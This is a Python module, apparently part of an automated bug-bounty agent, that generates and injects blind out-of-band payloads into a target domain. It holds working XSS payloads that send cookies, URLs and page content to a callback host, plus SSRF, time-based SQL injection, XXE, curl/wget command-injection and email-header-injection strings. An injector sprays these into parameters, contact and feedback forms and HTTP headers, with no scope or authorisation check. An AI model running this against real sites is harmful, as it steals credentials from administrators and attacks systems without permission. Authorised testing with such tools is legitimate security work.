"""
Bug Bounty Agent - Blind XSS / Out-of-Band Detection
Injects callback payloads that phone home when triggered.
Catches stored XSS, blind SSRF, and delayed execution bugs.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import logging
import urllib.parse
from typing import Optional

import httpx

from config import REQUEST_TIMEOUT, USER_AGENTS, MAX_CONCURRENT

logger = logging.getLogger(__name__)


def generate_blind_payloads(callback_url: str, target_id: str = "test") -> dict:
    """
    Generate blind XSS payloads that call back to your server when triggered.

    Args:
        callback_url: Your server URL (Burp Collaborator, interactsh, RequestBin, etc.)
        target_id: Identifier to track which injection triggered the callback.
    """

    # Clean callback URL
    cb = callback_url.rstrip("/")

    payloads = {
        "blind_xss": [
            # Classic blind XSS -- fires in admin panels, email viewers, log viewers
            f'"><script src={cb}/x/{target_id}></script>',
            f"'><script src={cb}/x/{target_id}></script>",
            f'<script src="{cb}/x/{target_id}"></script>',
            f'<img src=x onerror="fetch(\'{cb}/i/{target_id}?c=\'+document.cookie)">',
            f'"><img src=x onerror=fetch("{cb}/i/{target_id}?c="+document.cookie)>',
            f'<svg onload="fetch(\'{cb}/s/{target_id}?u=\'+location.href)">',

            # Polyglot -- works in multiple contexts
            f'jaVasCript:/*-/*`/*\\`/*\'/*"/**/(/* */oNcliCk=fetch("{cb}/p/{target_id}") )//',

            # Event handler variants -- trigger on different actions
            f'" onfocus="fetch(\'{cb}/f/{target_id}\')" autofocus="',
            f"' onfocus='fetch(`{cb}/f/{target_id}`)' autofocus='",
            f'<input onfocus=fetch("{cb}/in/{target_id}") autofocus>',
            f'<details open ontoggle=fetch("{cb}/d/{target_id}")>',
            f'<body onload=fetch("{cb}/b/{target_id}")>',
            f'<marquee onstart=fetch("{cb}/m/{target_id}")>x</marquee>',

            # Data exfiltration payloads
            f'<script>new Image().src="{cb}/steal/{target_id}?cookie="+document.cookie+"&url="+location.href</script>',
            f'<script>fetch("{cb}/full/{target_id}",{{method:"POST",body:JSON.stringify({{cookie:document.cookie,url:location.href,dom:document.body.innerHTML.substring(0,500)}})}})</script>',
        ],

        "blind_ssrf": [
            # Inject into URL parameters -- if server fetches it, you get a callback
            f"{cb}/ssrf/{target_id}",
            f"http://{cb.replace('https://', '').replace('http://', '')}/ssrf/{target_id}",
            f"{cb}/ssrf/{target_id}%23",  # Fragment bypass
            f"{cb}/ssrf/{target_id}%00",  # Null byte
        ],

        "blind_sqli": [
            # Time-based (causes delay if vulnerable)
            f"'; WAITFOR DELAY '0:0:5'--",
            f"' OR SLEEP(5)--",
            f"'; SELECT SLEEP(5)--",
            f"1; SELECT pg_sleep(5)--",
        ],

        "blind_xxe": [
            # XML External Entity -- calls back if XML is parsed
            f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "{cb}/xxe/{target_id}">]><foo>&xxe;</foo>',
            f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "{cb}/xxe/{target_id}">%xxe;]>',
        ],

        "blind_rce": [
            # Command injection -- pings your server if commands execute
            f"; curl {cb}/rce/{target_id}",
            f"| curl {cb}/rce/{target_id}",
            f"`curl {cb}/rce/{target_id}`",
            f"$(curl {cb}/rce/{target_id})",
            f"; wget {cb}/rce/{target_id}",
            f"| wget {cb}/rce/{target_id} -O /dev/null",
        ],

        "email_header_injection": [
            # If input goes into email headers
            f"test@test.com%0aBcc:{cb}/email/{target_id}",
            f"test@test.com\r\nBcc: attacker@evil.com",
        ],
    }

    return payloads


async def inject_blind_payloads(
    domain: str,
    callback_url: str,
    endpoints: list[str] = None,
    params: list[dict] = None,
) -> dict:
    """
    Inject blind XSS/SSRF payloads into all discovered parameters and forms.

    After running this, check your callback server for hits.
    Payloads may trigger minutes, hours, or days later (stored XSS in admin panels).
    """
    results = {
        "domain": domain,
        "callback_url": callback_url,
        "total_injected": 0,
        "injection_points": [],
        "payloads_used": [],
    }

    target_id = domain.replace(".", "_")
    payloads = generate_blind_payloads(callback_url, target_id)

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    sem = asyncio.Semaphore(MAX_CONCURRENT)

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:

        # Inject into known parameters (GET)
        if params:
            for param_info in params[:20]:
                url = param_info.get("url", base_url)
                param = param_info.get("param", "")
                if not param:
                    continue

                for payload in payloads["blind_xss"][:5]:
                    async with sem:
                        try:
                            encoded = urllib.parse.quote(payload, safe='')
                            test_url = f"{url}?{param}={encoded}"
                            await client.get(test_url, headers={"User-Agent": USER_AGENTS[0]})
                            results["total_injected"] += 1
                            results["injection_points"].append({
                                "type": "blind_xss_get",
                                "url": test_url,
                                "param": param,
                                "payload_preview": payload[:60],
                            })
                        except Exception:
                            pass

                # Also try SSRF payloads on URL-like params
                url_params = ["url", "uri", "src", "href", "link", "image", "file", "path", "redirect", "next", "callback"]
                if param.lower() in url_params:
                    for payload in payloads["blind_ssrf"][:2]:
                        async with sem:
                            try:
                                test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                                await client.get(test_url, headers={"User-Agent": USER_AGENTS[0]})
                                results["total_injected"] += 1
                                results["injection_points"].append({
                                    "type": "blind_ssrf",
                                    "url": test_url,
                                    "param": param,
                                })
                            except Exception:
                                pass

        # Inject into forms (POST) -- contact forms, feedback, search
        form_paths = ["/contact", "/feedback", "/support", "/comment", "/review", "/search"]
        common_fields = {
            "name": payloads["blind_xss"][0],
            "email": f"test@test.com",
            "message": payloads["blind_xss"][3],
            "comment": payloads["blind_xss"][1],
            "subject": payloads["blind_xss"][2],
            "body": payloads["blind_xss"][4],
            "feedback": payloads["blind_xss"][5],
            "q": payloads["blind_xss"][0],
            "search": payloads["blind_xss"][0],
        }

        for path in form_paths:
            url = f"{base_url}{path}"
            async with sem:
                try:
                    await client.post(
                        url,
                        data=common_fields,
                        headers={"User-Agent": USER_AGENTS[0]},
                    )
                    results["total_injected"] += 1
                    results["injection_points"].append({
                        "type": "blind_xss_form",
                        "url": url,
                        "method": "POST",
                        "fields_injected": list(common_fields.keys()),
                    })
                except Exception:
                    pass

        # Inject via headers (User-Agent, Referer, X-Forwarded-For)
        header_payloads = payloads["blind_xss"][:3]
        for i, hp in enumerate(header_payloads):
            async with sem:
                try:
                    await client.get(
                        base_url,
                        headers={
                            "User-Agent": hp,
                            "Referer": hp,
                            "X-Forwarded-For": f"127.0.0.1\r\n{hp}",
                        },
                    )
                    results["total_injected"] += 1
                    results["injection_points"].append({
                        "type": "blind_xss_headers",
                        "url": base_url,
                        "headers_injected": ["User-Agent", "Referer", "X-Forwarded-For"],
                    })
                except Exception:
                    pass

    results["note"] = (
        f"Injected {results['total_injected']} blind payloads. "
        f"Check your callback server at {callback_url} for incoming requests. "
        f"Blind XSS may trigger hours or days later when an admin views the data."
    )

    return results
